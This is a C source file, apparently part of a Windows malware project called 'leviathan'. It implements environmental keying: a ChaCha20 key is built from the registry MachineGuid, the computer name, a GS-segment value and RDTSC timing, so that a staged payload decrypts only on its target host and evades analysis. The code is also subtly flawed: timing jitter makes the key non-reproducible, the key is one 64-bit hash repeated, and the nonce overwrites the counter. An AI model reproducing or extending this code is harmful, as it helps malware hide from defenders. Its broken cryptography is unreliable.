#include "../include/leviathan.h"
/*
 * env_key_chacha.c — derive a ChaCha20 key from host entropy WITHOUT SHA.
 * Mixes:
 *   MachineGuid           (registry)
 *   ComputerNamePhysical
 *   stack canary RSP hash (FNV-1a)
 *   RDTSC jitter samples
 * Xors into a 256-bit ChaCha key. Payload only decrypts on the host it
 * was staged for. No static key, no SHA, no Tor fingerprinting.
 */
static void lv_fnv1a(const void*data,size_t n,u8*out32){
 u64 h=0xcbf29ce484222325ULL;const u8*p=data;
 for(size_t i=0;i<n;i++){h^=p[i];h*=0x100000001b3ULL;}
 memcpy(out32,&h,8);memcpy(out32+8,&h,8);
 memcpy(out32+16,&h,8);memcpy(out32+24,&h,8);
}
void lv_stealth5_env_key(u8 key32[32]){
 u8 buf[512];size_t pos=0;
 /* MachineGuid from registry */
 HKEY k;if(RegOpenKeyExA(HKEY_LOCAL_MACHINE,"SOFTWARE\\Microsoft\\Cryptography",0,1,&k)==0){
  DWORD sz=64;RegQueryValueExA(k,"MachineGuid",0,0,buf+pos,&sz);pos+=sz;RegCloseKey(k);}
 /* ComputerNamePhysicalDnsHostname */
 DWORD cnsz=64;GetComputerNameA((char*)(buf+pos),&cnsz);pos+=cnsz;
 /* stack canary — RSP value mixed */
 u64 rsp;rsp=__readgsqword(0x8);*(u64*)(buf+pos)=rsp;pos+=8;
 /* RDTSC jitter: 16 samples */
 for(int i=0;i<16;i++){u64 t=__rdtsc();*(u64*)(buf+pos)=t;pos+=8;_mm_pause();}
 lv_fnv1a(buf,pos,key32);
}
/* in-place ChaCha20 stream — RFC 7539 style, minimal */
static void lv_qround(u32*s,int a,int b,int c,int d){
 s[a]+=s[b];s[d]^=s[a];s[d]=(s[d]<<16)|(s[d]>>16);
 s[c]+=s[d];s[b]^=s[c];s[b]=(s[b]<<12)|(s[b]>>20);
 s[a]+=s[b];s[d]^=s[a];s[d]=(s[d]<<8)|(s[d]>>24);
 s[c]+=s[d];s[b]^=s[c];s[b]=(s[b]<<7)|(s[b]>>25);
}
void lv_stealth5_chacha20(const u8 key32[32],const u8 nonce12[12],u8*buf,size_t len){
 u32 s[16];s[0]=0x61707865;s[1]=0x3320646e;s[2]=0x79622d32;s[3]=0x6b206574;
 memcpy(s+4,key32,32);memcpy(s+12,nonce12,12);u32 ctr=0;u8 blk[64];
 while(len){u32 st[16];memcpy(st,s,64);for(int r=0;r<10;r++){lv_qround(st,0,4,8,12);lv_qround(st,1,5,9,13);lv_qround(st,2,6,10,14);lv_qround(st,3,7,11,15);lv_qround(st,0,5,10,15);lv_qround(st,1,6,11,12);lv_qround(st,2,7,8,13);lv_qround(st,3,4,9,14);}
  for(int i=0;i<12;i++)st[i]+=s[i];st[12]+=ctr;st[13]+=s[13];st[14]+=s[14];st[15]+=s[15];
  *(u32*)(s+12)=ctr++;
  size_t n=(len>64)?64:len;
  for(size_t i=0;i<n;i++)buf[i]^=((u8*)st)[i];
  buf+=n;len-=n;
 }
}
